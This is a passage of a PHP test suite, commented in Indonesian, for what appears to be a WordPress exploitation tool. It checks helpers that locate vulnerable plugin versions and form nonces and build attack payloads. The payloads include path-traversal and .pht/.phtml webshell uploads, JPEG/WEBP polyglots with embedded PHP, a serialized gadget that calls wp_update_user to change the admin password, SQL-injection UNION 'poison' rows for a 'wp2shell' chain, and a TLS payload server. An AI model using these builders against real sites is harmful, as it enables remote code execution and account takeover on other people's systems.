        && ($parsed[1]['upload_required'] ?? false) === true;
    $okA ? ok('pe_parse_forms OK (2 form, honeypot di-skip, required ke-flag)') : bad('pe_parse_forms: ' . json_encode($parsed));
    // 10b) forminator_parse_forms: form_id, upload, carrier Select, required dummy, honeypot skip
    $fmHtml = '<form id="forminator-module-77" class="forminator-ui forminator-custom-form" data-form-id="77">'
        . '<input type="file" name="upload-1" class="forminator-input-file">'
        . '<select name="select-1" data-required="true"><option value="a">A</option><option value="b" selected>B</option></select>'
        . '<input type="text" name="text-1" data-required="true" value="">'
        . '<input type="email" name="email-1" data-required="true" value="">'
        . '<input type="text" name="input_3" value="">'
        . '<input type="hidden" name="forminator_nonce" value="abc123">'
        . '<input type="hidden" name="form_id" value="77">'
        . '<input type="hidden" name="form_type" value="default">'
        . '<input type="hidden" name="render_id" value="0">'
        . '<input type="hidden" name="action" value="forminator_submit_form_custom-forms">'
        . '</form>';
    $fmp = forminator_parse_forms($fmHtml, 'http://x/fm');
    $okFm = count($fmp) === 1
        && ($fmp[0]['form_id'] ?? '') === '77'
        && ($fmp[0]['carrier'] ?? '') === 'select-1'
        && ($fmp[0]['uploads'] ?? []) === ['upload-1']
        && ($fmp[0]['nonce'] ?? '') === 'abc123'
        && ($fmp[0]['values']['select-1'] ?? '') === 'b'
        && ($fmp[0]['values']['text-1'] ?? '') === 'bbhx'
        && ($fmp[0]['values']['email-1'] ?? '') === 'bbhx@example.com'
        && !isset($fmp[0]['values']['input_3']);
    $okFm ? ok('forminator_parse_forms OK (carrier select-1, required keisi, honeypot di-skip)')
          : bad('forminator_parse_forms: ' . json_encode($fmp));
    // 10c) ninja-forms-uploads: matching versi + parser nonce + vektor per versi
    $nfuHits = array_column(vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.26']], null), 'slug');
    $nfuSafe = vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.27']], null);
    $nfuSafe2 = vuln_hits(['ninja-forms-uploads' => ['version' => '3.3.37']], null);
    (in_array('ninja-forms-uploads', $nfuHits) && empty($nfuSafe) && empty($nfuSafe2))
        ? ok('vuln: ninja-forms-uploads 3.3.26 kena, 3.3.27/3.3.37 tidak (patched)')
        : bad('vuln: ninja-forms-uploads matching versi salah');
    $v24 = nfu_vectors('3.3.24', 'bbhx');
    $v25 = nfu_vectors('3.3.25', 'bbhx');
    $v26 = nfu_vectors('3.3.26', 'bbhx');
    $v27 = nfu_vectors('3.3.27', 'bbhx');
    $okNfu = nfu_parse_nonce('{"success":true,"data":{"nonce":"9d66dd4ba0","nonce_expiry":1798690074}}') === '9d66dd4ba0'
        && nfu_parse_nonce('{"success":false,"data":[]}') === ''
        && nfu_parse_nonce('0') === ''
        && count($v24) === 2 && ($v24[0]['dest'] ?? '') === '../../../bbhx.php' && ($v24[0]['url'] ?? '') === '/wp-content/bbhx.php'
        && count($v25) === 2 && ($v25[0]['dest'] ?? '') === 'bbhx.phtml'
        && count($v26) === 1 && ($v26[0]['dest'] ?? '') === 'bbhx.pht' && has($v26[0]['url'], '/ninja-forms/tmp/bbhx.pht')
        && empty($v27);
    $okNfu ? ok('nfu_parse_nonce + nfu_vectors OK (3.3.24 traversal .php, 3.3.25 .phtml, 3.3.26 .pht, 3.3.27 kosong)')
           : bad('nfu helpers: nonce/vectors salah ' . json_encode([$v24, $v25, $v26, $v27]));
    // 10d) acf-extended: matching versi + parser nonce dari acf.data
    $acfeHits = array_column(vuln_hits(['acf-extended' => ['version' => '0.9.1.1']], null), 'slug');
    $acfeSafe = vuln_hits(['acf-extended' => ['version' => '0.9.2']], null);
    $acfeSafe2 = vuln_hits(['acf-extended' => ['version' => '0.9.3']], null);
    (in_array('acf-extended', $acfeHits) && empty($acfeSafe) && empty($acfeSafe2))
        ? ok('vuln: acf-extended 0.9.1.1 kena, 0.9.2/0.9.3 tidak (patched)')
        : bad('vuln: acf-extended matching versi salah');
    $acfeSample = 'acf.data = {"admin_url":"http:\/\/x\/wp-admin\/","ajaxurl":"http:\/\/x\/wp-admin\/admin-ajax.php","nonce":"0edc65e5a2","acf_version":"6.8.13.1","wp_version":"7.2"};';
    $an = acfe_parse_nonce($acfeSample);
    $okAcfe = is_array($an) && ($an['nonce'] ?? '') === '0edc65e5a2' && ($an['acf_version'] ?? '') === '6.8.13.1'
        && acfe_parse_nonce('<script>var x = {"nonce":"deadbeef01"};</script>') === null
        && acfe_parse_nonce('') === null;
    $okAcfe ? ok('acfe_parse_nonce OK (nonce+acf_version dari acf.data; nonce lain di halaman non-ACF di-skip)')
            : bad('acfe_parse_nonce salah: ' . json_encode($an));
    // 10e) the-events-calendar: matching versi + builder payload (gadget object + callable plain-array)
    $tecHits = array_column(vuln_hits(['the-events-calendar' => ['version' => '6.17.3']], null), 'slug');
    $tecSafe = vuln_hits(['the-events-calendar' => ['version' => '6.17.3.1']], null);
    $tecSafe2 = vuln_hits(['the-events-calendar' => ['version' => '6.17.4.1']], null);
    (in_array('the-events-calendar', $tecHits) && empty($tecSafe) && empty($tecSafe2))
        ? ok('vuln: the-events-calendar 6.17.3 kena, 6.17.3.1/6.17.4.1 tidak (patched)')
        : bad('vuln: the-events-calendar matching versi salah');
    $tecObj = tec_widget_instance('object', ['callback' => 'wp_update_user', 'ids' => [['ID' => 1, 'user_pass' => 'x']]]);
    $tecCal = tec_widget_instance('callable', ['classes' => ['ID' => true, 'user_pass' => true, 'zz' => 'wp_update_user']]);
    $okTecObj = starts_with($tecObj, 'a:2:{i:0;O:') && has($tecObj, 'i:1;X}')
        && has($tecObj, tec_gadget_class()) && has($tecObj, 's:8:"callback";s:14:"wp_update_user";')
        && has($tecObj, 's:2:"ID";i:1;');
    $okTecCal = unserialize($tecCal) === ['classes' => ['ID' => true, 'user_pass' => true, 'zz' => 'wp_update_user']];
    ($okTecObj && $okTecCal)
        ? ok('tec_widget_instance OK (gadget object ekor-invalid + callable plain-array wp_update_user)')
        : bad('tec_widget_instance salah: ' . json_encode([$tecObj, $tecCal]));
    // 10f) activitypub: matching versi + polyglot payload + lint router + URL cache ekspektasi
    $apHits = array_column(vuln_hits(['activitypub' => ['version' => '9.4.3']], null), 'slug');
    $apSafe = vuln_hits(['activitypub' => ['version' => '9.4.4']], null);
    $apSafe2 = vuln_hits(['activitypub' => ['version' => '9.5.0']], null);
    (in_array('activitypub', $apHits) && empty($apSafe) && empty($apSafe2))
        ? ok('vuln: activitypub 9.4.3 kena, 9.4.4/9.5.0 tidak (patched)')
        : bad('vuln: activitypub matching versi salah');
    $apPoly = ap_polyglot();
    $apRtr = ap_router_file();
    $o4 = []; $rc4 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($apRtr) . ' 2>&1', $o4, $rc4);
    $apU = ap_expected_urls('http://x.test/wp-content/uploads', 'http://1.2.3.4:8080/p/251');
    $okApPoly = starts_with($apPoly, 'RIFF') && has($apPoly, 'WEBP') && has($apPoly, '<?php') && has($apPoly, 'bbhx');
    $okApUrl = ($apU['php'] ?? '') === 'http://x.test/wp-content/uploads/activitypub/emoji/1.2.3.4/' . md5('/p/251') . '.php'
        && ($apU['webp'] ?? '') !== ($apU['php'] ?? '');
    $okApImg = ap_parse_cached_img('<img src="http://c.test/wp-content/uploads/activitypub/emoji/h/abc.php" alt="x" title="x" class="emoji" width="20" height="20" draggable="false" />', 'http://r.test/p/251')
        === 'http://c.test/wp-content/uploads/activitypub/emoji/h/abc.php';
    @unlink($apRtr);
    (($okApPoly && $rc4 === 0 && $okApUrl && $okApImg)
        ? ok('activitypub payload/router OK (polyglot RIFF+PHP, router lint bersih, URL cache md5(path), parse img emoji)')
        : bad('activitypub helpers: poly=' . var_export($okApPoly, true) . ' lint=' . $rc4 . ' url=' . var_export($okApUrl, true) . ' img=' . var_export($okApImg, true)));
    // 10g) gravityforms: matching versi + state hash + parse form + filter rung + parse respons async
    $gfHits = array_column(vuln_hits(['gravityforms' => ['version' => '3.2.1']], null), 'slug');
    $gfSafe = vuln_hits(['gravityforms' => ['version' => '3.2.3']], null);
    $gfSafe2 = vuln_hits(['gravityforms' => ['version' => '3.3.0']], null);
    (in_array('gravityforms', $gfHits) && empty($gfSafe) && empty($gfSafe2))
        ? ok('vuln: gravityforms 3.2.1 kena, 3.2.3/3.3.0 tidak (patched)')
        : bad('vuln: gravityforms matching versi salah');
    $gfStateJson = json_encode(['form_id' => '7d991c557974487d4a9e6994dac13eec', 'url' => ['aaa', 'bbb'], 'form_id2' => 'x']);
    $gfState = base64_encode(json_encode([$gfStateJson, 'sig123', 1798728597]));
    (gf_state_hash($gfState) === '7d991c557974487d4a9e6994dac13eec' && gf_state_hash('') === '' && gf_state_hash('!!!') === '')
        ? ok('gf_state_hash OK (base64 JSON -> hash direktori form)')
        : bad('gf_state_hash: ' . var_export(gf_state_hash($gfState), true));
    $gfHtml = "<form method='post' enctype='multipart/form-data' id='gform_1' action='/?page_id=17' data-formid='1' novalidate>"
        . "<input type='hidden' name='state_1' value='" . $gfState . "' />"
        . "<input name='input_1' id='input_1_1' type='file' class='' />"
        . "<input name='input_2' id='input_1_2' type='text' value='' aria-required=\"true\" />"
        . "<span class='gform_fileupload_rules'>Accepted file types: jpg, Max. file size: 40 MB.</span>"
        . "<input type='submit' name='gform_submit' value='1' /></form>";
    $gfc = gf_parse_forms($gfHtml, 'http://x/?page_id=17');
    $okGfParse = count($gfc) === 1
        && ($gfc[0]['form_id'] ?? '') === '1'
        && ($gfc[0]['field_id'] ?? 0) === 1
        && ($gfc[0]['action'] ?? '') === 'http://x/?page_id=17'
        && ($gfc[0]['values']['input_2'] ?? '') === 'bbhx'
        && ($gfc[0]['dir_hash'] ?? '') === '7d991c557974487d4a9e6994dac13eec'
        && ($gfc[0]['rules_allowed'] ?? []) === ['jpg']
        && ($gfc[0]['settings'] ?? null) === null;
    $okGfParse ? ok('gf_parse_forms OK (form_id, field file, action absolut, dummy required, state hash, rules jpg)')
        : bad('gf_parse_forms: ' . json_encode($gfc));
    $gfState2 = base64_encode(json_encode([json_encode(['form_id' => 'aaaabbbbccccdddd']), 'sig', 1]));
    $gfHtml2 = "<form method='post' id='gform_2' action='http://x/f' data-formid='2' novalidate>"
        . "<div id='gform_multifile_upload_2_3' data-settings='" . htmlspecialchars(json_encode([
            'url' => 'http://x/?gf_page=slug',
            'file_data_name' => 'file',
            'multipart_params' => ['form_id' => 2, 'field_id' => 3, '_gform_file_upload_nonce_2_3' => 'nn11'],
            'filters' => ['mime_types' => [['extensions' => '*']]],
            'gf_vars' => ['disallowed_extensions' => ['php']],
        ]), ENT_QUOTES) . "' class='gform_fileupload_multifile'></div>"
        . "<input type='hidden' name='state_2' value='" . $gfState2 . "' /></form>";
    $gfc3 = gf_parse_forms($gfHtml2, 'http://x/f');
    $okGfMf = count($gfc3) === 1
        && ($gfc3[0]['form_id'] ?? '') === '2'
        && ($gfc3[0]['field_id'] ?? 0) === 3
        && ($gfc3[0]['dir_hash'] ?? '') === 'aaaabbbbccccdddd'
        && (($gfc3[0]['settings']['url'] ?? '') === 'http://x/?gf_page=slug')
        && (($gfc3[0]['settings']['multipart_params']['_gform_file_upload_nonce_2_3'] ?? '') === 'nn11');
    $okGfMf ? ok('gf_parse_forms multifile OK (div plupload -> field_id 3, settings url+nonce, state hash)')
        : bad('gf_parse_forms multifile: ' . json_encode($gfc3));
    $gfRungs = gf_filter_rungs(gf_rungs(), $gfc[0]);
    $okGfRung = count($gfRungs) === 1 && ($gfRungs[0]['ext'] ?? '') === 'jpg';
    $gfSettings = ['url' => 'http://x/?gf_page=slug', 'multipart_params' => ['form_id' => 1, 'field_id' => 1, '_gform_file_upload_nonce_1_1' => 'n'], 'filters' => ['mime_types' => [['extensions' => '*']]], 'gf_vars' => ['disallowed_extensions' => ['php', 'phtml', 'phar']]];
    $gfc2 = $gfc[0];
    $gfc2['settings'] = $gfSettings;
    $gfc2['rules_allowed'] = null;
    $gfRungs2 = gf_filter_rungs(gf_rungs(), $gfc2);
    $exts2 = array_column($gfRungs2, 'ext');
    $okGfRung2 = !in_array('php', $exts2, true) && !in_array('phtml', $exts2, true) && in_array('jpg', $exts2, true) && in_array('pht', $exts2, true);
    (($okGfRung && $okGfRung2)
        ? ok('gf_filter_rungs OK (rules jpg -> 1 rung; data-settings disallowed php/phtml -> hilang, pht tetep)')
        : bad('gf_filter_rungs: ' . json_encode([$exts2])));
    $gfAsync = gf_parse_async_resp('{"status":"ok","data":{"temp_filename":"gf_1DnappcOKATtCAb8T13WJYqihzvKXgwJ.jpg","uploaded_filename":"x.jpg"}}');
    $gfAsyncBad = gf_parse_async_resp('{"status":"error","error":{"code":104,"message":"The uploaded file type is not allowed."}}');
    $gfPoly = gf_rung_content('jpg');
    $okGfAsync = ($gfAsync['ok'] ?? false) === true && ($gfAsync['temp'] ?? '') === 'gf_1DnappcOKATtCAb8T13WJYqihzvKXgwJ.jpg'
        && ($gfAsyncBad['ok'] ?? true) === false
        && starts_with($gfPoly, "\xFF\xD8") && has($gfPoly, '<?php') && has($gfPoly, 'bbhx');
    $okGfAsync ? ok('gf async parse + polyglot JPEG OK') : bad('gf async/polyglot: ' . json_encode([$gfAsync, $gfAsyncBad]));
    // 10g2) gravityforms CVE-2026-121566/118130: vuln matching + oracle state parse + REST signed URL + cpi landing + post_image parse
    $gfCves1 = array_column(vuln_hits(['gravityforms' => ['version' => '3.2.1']], null), 'cve');
    $gfCves2 = array_column(vuln_hits(['gravityforms' => ['version' => '3.2.2']], null), 'cve');
    $gfCves3 = array_column(vuln_hits(['gravityforms' => ['version' => '3.2.3']], null), 'cve');
    (in_array('CVE-2026-121566', $gfCves1, true) && in_array('CVE-2026-118130', $gfCves1, true)
        && in_array('CVE-2026-19513', $gfCves1, true)
        && in_array('CVE-2026-121566', $gfCves2, true) && !in_array('CVE-2026-118130', $gfCves2, true)
        && !in_array('CVE-2026-19513', $gfCves2, true) && empty($gfCves3))
        ? ok('vuln: gravityforms 3.2.1 kena 121566+118130+19513, 3.2.2 kena 121566 saja (118130 fix 3.2.2), 3.2.3 bersih')
        : bad('vuln: gravityforms cve 121566/118130 matching: ' . json_encode([$gfCves1, $gfCves2, $gfCves3]));
    $gfAjaxBody = '<!-- gf:json_start -->' . json_encode(['success' => true, 'data' => ['form_markup' =>
        "<input type='hidden' name='state_2' value='" . base64_encode(json_encode([json_encode(['form_id' => 'abc', 'url' => ['aaa', 'bbb']]), 'sig', 1])) . "' />"]]) . '<!-- gf:json_end -->';
    $gfOraUrl = gf_oracle_state_url($gfAjaxBody, 2);
    (is_array($gfOraUrl) && ($gfOraUrl[1] ?? '') === 'bbb' && gf_oracle_state_url('<html>x</html>', 2) === null)
        ? ok('gf_oracle_state_url OK (parse state url [full,base] dri respons admin-ajax; tanpa state -> null)')
        : bad('gf_oracle_state_url: ' . var_export($gfOraUrl, true));
    $gfSigned = gf_rest_signed_url('http://x.test', 'forms/1', 'GET', 'pub123', 'priv456', 1700000000);
    $gfQ = [];
    parse_str((string) parse_url($gfSigned, PHP_URL_QUERY), $gfQ);
    $gfSigExp = base64_encode(hash_hmac('sha1', 'pub123:GET:forms/1:1700000000', 'priv456', true));
    (($gfQ['gfapi_route'] ?? '') === 'forms/1' && ($gfQ['api_key'] ?? '') === 'pub123'
        && (int) ($gfQ['expires'] ?? 0) === 1700000000 && ($gfQ['signature'] ?? '') === $gfSigExp)
        ? ok('gf_rest_signed_url OK (gfapi_route+api_key+expires+HMAC-SHA1 signature)')
        : bad('gf_rest_signed_url: ' . json_encode($gfQ));
    $gfCfg = ['form_id' => '2', 'dir_hash' => 'deadbeef'];
    $gfCpi = gf_cpi_landing_urls('http://x.test/wp-content/uploads', $gfCfg, 'bbhx', 'php');
    $gfYm = date('Y/m');
    (($gfCpi[0] ?? '') === 'http://x.test/wp-content/uploads/' . $gfYm . '/bbhx.php'
        && in_array('http://x.test/wp-content/uploads/gravity_forms/2-deadbeef/' . $gfYm . '/bbhx.php', $gfCpi, true))
        ? ok('gf_cpi_landing_urls OK (media <Y>/<M> duluan + gravity_forms <y>/<m>)')
        : bad('gf_cpi_landing_urls: ' . json_encode($gfCpi));
    $gfPicHtml = "<form method='post' id='gform_5' action='/?p=5' data-formid='5' novalidate>"
        . "<input type='hidden' name='state_5' value='" . base64_encode(json_encode([json_encode(['form_id' => 'ffff000011112222']), 's', 1])) . "' />"
        . "<div class='ginput_container ginput_container_post_image gform-grid-row'><span><input name='input_2' id='input_2_2' type='file' aria-describedby='gfield_upload_rules_5_2' /></span>"
        . "<span id='gfield_upload_rules_5_2'>Accepted file types: php.</span></div>"
        . "<input name='input_3' type='text' aria-required='true' /></form>";
    $gfpic = gf_parse_forms($gfPicHtml, 'http://x/?p=5');
    (count($gfpic) === 1 && (int) ($gfpic[0]['post_image_field'] ?? 0) === 2
        && ($gfpic[0]['dir_hash'] ?? '') === 'ffff000011112222'
        && ($gfpic[0]['rules_allowed'] ?? []) === ['php']
        && ($gfpic[0]['values']['input_3'] ?? '') === 'bbhx')
        ? ok('gf_parse_forms post_image OK (post_image_field=2, state hash, rules php, required dummy)')
        : bad('gf_parse_forms post_image: ' . json_encode($gfpic));
    // 10g3) gravityforms CVE-2026-118130: rules empty segment + field hidden + gform_uploaded_files + tmp URL
    $rp1 = gf_rules_parse('Accepted file types: jpg, , Max. file size: 40 MB.');
    $rp2 = gf_rules_parse('Accepted file types: jpg, Max. file size: 40 MB.');
    $rp3 = gf_rules_parse('Accepted file types: jpg, .');
    $rp4 = gf_rules_parse('Accepted file types: , jpg, Max. file size: 40 MB.');
    $rp5 = gf_rules_parse('Accepted file types: jpg.');
    ($rp1['empty_segment'] === true && $rp1['allowed'] === ['jpg']
        && $rp2['empty_segment'] === false && $rp2['allowed'] === ['jpg']
        && $rp3['empty_segment'] === true && $rp3['allowed'] === ['jpg']
        && $rp4['empty_segment'] === true && $rp4['allowed'] === ['jpg']
        && $rp5['empty_segment'] === false && $rp5['allowed'] === ['jpg'])
        ? ok('gf_rules_parse OK (empty segment "jpg, ," / "jpg, ." / ", jpg" terdeteksi; "jpg," & "jpg." polos tidak)')
        : bad('gf_rules_parse: ' . json_encode([$rp1, $rp2, $rp3, $rp4, $rp5]));
    $gfTmpHtml = "<form method='post' enctype='multipart/form-data' id='gform_1' action='/?page_id=17' data-formid='1' novalidate>"
        . "<input type='hidden' name='state_1' value='" . $gfState . "' />"
        . "<div id='field_1_1' class='gfield gfield--type-fileupload gfield_visibility_hidden'>"
        . "<input name='input_1' id='input_1_1' type='file' /><span id='gfield_upload_rules_1_1'>Accepted file types: jpg, , Max. file size: 40 MB.</span></div>"
        . "<div id='field_1_2' class='gfield gfield--type-text'><input name='input_2' id='input_1_2' type='text' aria-required='true' /></div></form>";
    $gft = gf_parse_forms($gfTmpHtml, 'http://x/?page_id=17');
    (count($gft) === 1 && ($gft[0]['empty_segment'] ?? false) === true && ($gft[0]['field_hidden'] ?? false) === true
        && ($gft[0]['rules_allowed'] ?? []) === ['jpg'] && ($gft[0]['dir_hash'] ?? '') === '7d991c557974487d4a9e6994dac13eec')
        ? ok('gf_parse_forms 118130 OK (empty_segment=true, field_hidden=true, rules jpg, dir_hash)')
        : bad('gf_parse_forms 118130: ' . json_encode($gft));
    $upJson = json_encode(['input_1' => [['uploaded_filename' => 'bbhx.php', 'temp_filename' => '6b39414e395e2_input_1_abc.php', 'id' => '1']]]);
    $upHtmlA = "<input type='hidden' name='gform_uploaded_files' id='gform_uploaded_files_1' value='" . htmlspecialchars($upJson, ENT_QUOTES) . "' />";
    $upHtmlB = "<input value='" . $upJson . "' type='hidden' id='gform_uploaded_files_1' name='gform_uploaded_files' />";
    $upA = gf_parse_uploaded_files($upHtmlA); $upB = gf_parse_uploaded_files($upHtmlB);
    (($upA['input_1'][0]['temp_filename'] ?? '') === '6b39414e395e2_input_1_abc.php'
        && ($upA['input_1'][0]['uploaded_filename'] ?? '') === 'bbhx.php'
        && ($upB['input_1'][0]['temp_filename'] ?? '') === '6b39414e395e2_input_1_abc.php'
        && gf_parse_uploaded_files('<html>gak ada</html>') === []
        && gf_parse_uploaded_files("<input name='gform_uploaded_files' value='bukan json' />") === [])
        ? ok('gf_parse_uploaded_files OK (entity & urutan attr beda; json invalid/kosong -> [])')
        : bad('gf_parse_uploaded_files: ' . json_encode([$upA, $upB]));
    $tmpCfg = ['form_id' => '1', 'dir_hash' => '7d991c557974487d4a9e6994dac13eec'];
    $tmpUrl = gf_tmp_landing_url('http://x.test/wp-content/uploads/', $tmpCfg, '6b39_input_1_abc.php');
    (($tmpUrl === 'http://x.test/wp-content/uploads/gravity_forms/1-7d991c557974487d4a9e6994dac13eec/tmp/6b39_input_1_abc.php')
        && gf_tmp_landing_url('http://x.test/wp-content/uploads', $tmpCfg, '../x.php') === ''
        && gf_tmp_landing_url('http://x.test/wp-content/uploads', ['form_id' => '1', 'dir_hash' => 'zz'], 'a.php') === '')
        ? ok('gf_tmp_landing_url OK (gravity_forms/<form>-<hash>/tmp/<temp>; traversal/hash invalid ditolak)')
        : bad('gf_tmp_landing_url: ' . var_export($tmpUrl, true));
    // 10h) wp-rocket: matching versi + beacon data parse + hosted link + font URL + lint server TLS
    $wrHits = array_column(vuln_hits(['wp-rocket' => ['version' => '3.24.1']], null), 'slug');
    $wrSafe = vuln_hits(['wp-rocket' => ['version' => '3.24.2']], null);
    (in_array('wp-rocket', $wrHits) && empty($wrSafe))
        ? ok('vuln: wp-rocket 3.24.1 kena, 3.24.2 tidak (patched)')
        : bad('vuln: wp-rocket matching versi salah');
    $bdHtml = '<script>var rocket_beacon_data = {"ajax_url":"http:\/\/x\/wp-admin\/admin-ajax.php","nonce":"2ff36599b3","url":"http:\/\/x","is_mobile":false,"processed_extensions":["woff2","woff","ttf"]};</script>';
    $bd = wpr_beacon_data($bdHtml);
    $okBd = is_array($bd) && ($bd['nonce'] ?? '') === '2ff36599b3' && ($bd['url'] ?? '') === 'http://x'
        && ($bd['processed_extensions'][0] ?? '') === 'woff2'
        && wpr_beacon_data('<html>gak ada beacon</html>') === null;
    $okBd ? ok('wpr_beacon_data OK (nonce+url+processed_extensions; tanpa beacon -> null)')
        : bad('wpr_beacon_data: ' . json_encode($bd));
    $wrHref = 'http://x/wp-content/cache/fonts/1/google-fonts/css/0/d/f/8f4c77e94ce289ff102778c699db9.css';
    $linkHtml = '<link crossorigin data-wpr-hosted-gf-parameters="x=//fonts.googleapis.com/css2?family=Pwn.woff2" href="' . $wrHref . '" rel="preload">';
    $okWrLink = wpr_parse_hosted_link($linkHtml) === $wrHref
        && wpr_font_url_from_css($wrHref, 'bbhx.php') === 'http://x/wp-content/cache/fonts/1/google-fonts/fonts/bbhx.php';
    $okWrLink ? ok('wpr hosted-link + font URL derivasi OK') : bad('wpr link/font url: ' . wpr_parse_hosted_link($linkHtml));
    $wrSrv = wpr_server_script('/tmp/c.pem', '/tmp/k.pem', 'payload.test', 8443);
    $o5 = []; $rc5 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($wrSrv) . ' 2>&1', $o5, $rc5);
    $rc5 === 0 ? ok('wpr payload server TLS lint OK') : bad('wpr server lint: ' . implode("\n", $o5));
    @unlink($wrSrv);
    // 10i) wp2shell (core): matching versi + payload builder + poison graph + parser
    $w2sHit = array_column(vuln_hits([], '7.0.1'), 'cve');
    $w2sSafe = vuln_hits([], '7.0.2');
    $w2sSql = array_column(vuln_hits([], '6.8.5'), 'cve');
    $okW2sVer = w2s_version_affected('6.9.4') && !w2s_version_affected('6.9.5')
        && w2s_version_affected('7.0.1') && !w2s_version_affected('7.0.2')
        && !w2s_version_affected('6.8.5') && !w2s_version_affected('7.2')
        && in_array('CVE-2026-63030 + CVE-2026-60137', $w2sHit, true)
        && empty($w2sSafe) && in_array('CVE-2026-60137', $w2sSql, true)
        && count($w2sSql) === 1;
    $okW2sVer ? ok('vuln: core wp2shell 6.9.0-6.9.4/7.0.0-7.0.1 kena, 6.9.5/7.0.2/7.2 aman, 6.8.x SQLi doang')
        : bad('wp2shell versi: ' . json_encode([$w2sHit, $w2sSafe, $w2sSql]));
    $w2sRow = w2s_sql_post_row('1', ['content' => 'AB', 'title' => 't', 'status' => 'draft', 'post_type' => 'page']);
    $w2sCols = explode(',', substr($w2sRow, 7));
    $w2sPl = w2s_union_payload('0) AND 1=0-- x');
    $w2sInner = $w2sPl['requests'][1]['body']['requests'] ?? [];
    $w2sPl2 = w2s_union_payload('x', [['method' => 'POST', 'path' => '/wp/v2/users', 'body' => ['username' => 'u']]]);
    $w2sInner2 = $w2sPl2['requests'][1]['body']['requests'] ?? [];
    $okW2sPayload = w2s_uri_encode("a b/c\n") === 'a%20b%2Fc%0A'
        && count($w2sCols) === 23 && has($w2sRow, '0x4142') && has($w2sRow, '0x74') && has($w2sRow, '0x6472616674') && has($w2sRow, '0x70616765')
        && ($w2sPl['requests'][0]['path'] ?? '') === '///'
        && count($w2sInner) === 4
        && starts_with($w2sInner[1]['path'] ?? '', '/wp/v2/widgets?author_exclude=0%29%20AND%201%3D0--%20x&per_page=500&orderby=none')
        && count($w2sInner2) === 6 && ($w2sInner2[4]['path'] ?? '') === '/wp/v2/users'
        && has(json_encode($w2sPl2), '"body":{}')
        && w2s_oembed_cache_key('http://x/?p=1#tok0') === md5('http://x/?p=1#tok0' . W2S_EMBED_ATTRS)
        && w2s_embed_shortcode('http://x/?p=1') === '[embed width="500" height="750"]http://x/?p=1[/embed]';
    $okW2sPayload ? ok('w2s payload builders OK (uri_encode, row 23 kolom hex, outer+inner batch desync, oembed key/embed)')
        : bad('w2s payload builders: ' . json_encode([count($w2sCols), $w2sInner[1] ?? null, count($w2sInner2)]));
    $w2sG = ['changeset_id' => 101, 'oembed_id' => 102, 'navitem_id' => 103, 'reentry_id' => 104, 'outer_id' => 1800000001, 'inner_id' => 1800000002, 'admin_id' => 7];
    $w2sCs = w2s_build_changeset(103, 1800000002, 7);
    $w2sRows = w2s_build_poison_rows($w2sG, $w2sCs, 'http://x/?p=1');
    $w2sCsj = json_decode($w2sCs, true);
    $okW2sRows = substr_count($w2sRows, 'SELECT ') === 7 && substr_count($w2sRows, ' UNION ALL ') === 6
        && has($w2sRows, '@_wp2s:=IFNULL(@_wp2s,0)+1)=1,102') && has($w2sRows, '0x637573746f6d697a655f6368616e6765736574') // customize_changeset
        && has($w2sRows, '0x7061727365') && has($w2sRows, '0x72657175657374') // parse, request
        && ($w2sCsj['nav_menu_item[103]']['user_id'] ?? 0) === 7
        && ($w2sCsj['nav_menu_item[103]']['value']['object_id'] ?? 0) === 1800000002
        && has($w2sCs, 'nav_menu_item[103]');
    $okW2sRows ? ok('w2s poison graph OK (7 row UNION ALL, changeset user_id admin, loop outer/inner, status parse+type request)')
        : bad('w2s poison rows: ' . json_encode([substr_count($w2sRows, 'SELECT '), $w2sCsj]));
    $w2sMarker = 'deadbeefcafebabe';
    $w2sFakeRes = ['body' => '{"responses":[{"status":400},{"status":200,"body":{"responses":[{"status":201,"body":{"id":9}},{"status":200}]}}]}'];
    $w2sFakeScalar = ['body' => '{"responses":[{"body":{"rendered":"' . $w2sMarker . bin2hex('wp_users') . '"}}]}'];
    $w2sNested = w2s_nested_responses($w2sFakeRes);
    $okW2sParse = w2s_decode_union($w2sFakeScalar, $w2sMarker) === 'wp_users'
        && w2s_decode_union(['body' => 'no marker'], $w2sMarker) === null
        && is_array($w2sNested) && ($w2sNested[0]['status'] ?? 0) === 201
        && w2s_batch_ok(['body' => '{"responses":[]}']) === true
        && w2s_batch_ok(['body' => '<html>404</html>']) === false;
    $okW2sParse ? ok('w2s parser OK (decode_union marker+hex, nested batch responses[1].body.responses, batch_ok)')
        : bad('w2s parser: ' . json_encode([$w2sNested, w2s_decode_union($w2sFakeScalar, $w2sMarker)]));
    // 10j) php2shell: DB versi + gate + pilih profil + parser leak + layout ht + builder
    $p2sIds = function ($pv) {
        $ids = [];
        foreach (stack_hits(['php_version' => $pv, 'server' => ['product' => 'apache', 'version' => '2.4.68']]) as $hh) $ids[] = $hh['id'];
        return $ids;
    };
    $okP2sVer = in_array('CVE-2026-109618', $p2sIds('8.4.26'), true)
        && in_array('CVE-2026-109618', $p2sIds('8.3.35'), true)
        && !in_array('CVE-2026-109618', $p2sIds('8.4.27'), true)
        && !in_array('CVE-2026-109618', $p2sIds('8.3.36'), true)
        && !in_array('CVE-2026-109618', $p2sIds('8.2.35'), true)
        && !in_array('CVE-2026-109618', $p2sIds('8.5.12'), true)
        && in_array('CVE-2026-109618', $p2sIds('8.1.33'), true)
        && !in_array('CVE-2026-109618', $p2sIds('8.6.0'), true);
    $okP2sVer ? ok('vuln: php2shell 8.4.26/8.3.35/8.1.33 kena, 8.2.35/8.3.36/8.4.27/8.5.12/8.6.0 aman')
        : bad('php2shell versi DB: ' . json_encode([$p2sIds('8.4.26'), $p2sIds('8.4.27'), $p2sIds('8.6.0')]));
    $gV = p2s_gate(['php_version' => '8.4.26']);
    $gS = p2s_gate(['php_version' => '8.4.27']);
    $gU = p2s_gate(['php_version' => null]);
    ($gV['state'] === 'vuln' && $gS['state'] === 'safe' && $gU['state'] === 'unknown')
        ? ok('p2s_gate: 8.4.26 vuln, 8.4.27 safe, tanpa versi unknown')
        : bad('p2s_gate: ' . json_encode([$gV['state'], $gS['state'], $gU['state']]));
    list($ppA, $ppAw) = p2s_pick_profile(['php_version' => '8.4.26', 'server' => ['product' => 'apache', 'version' => '2.4.68']]);
    list($ppN, $ppNw) = p2s_pick_profile(['php_version' => '8.4.27', 'server' => ['product' => 'apache']]);
    list($ppF, $ppFw) = p2s_pick_profile(['php_version' => '8.4.26', 'server' => ['product' => 'nginx']]);
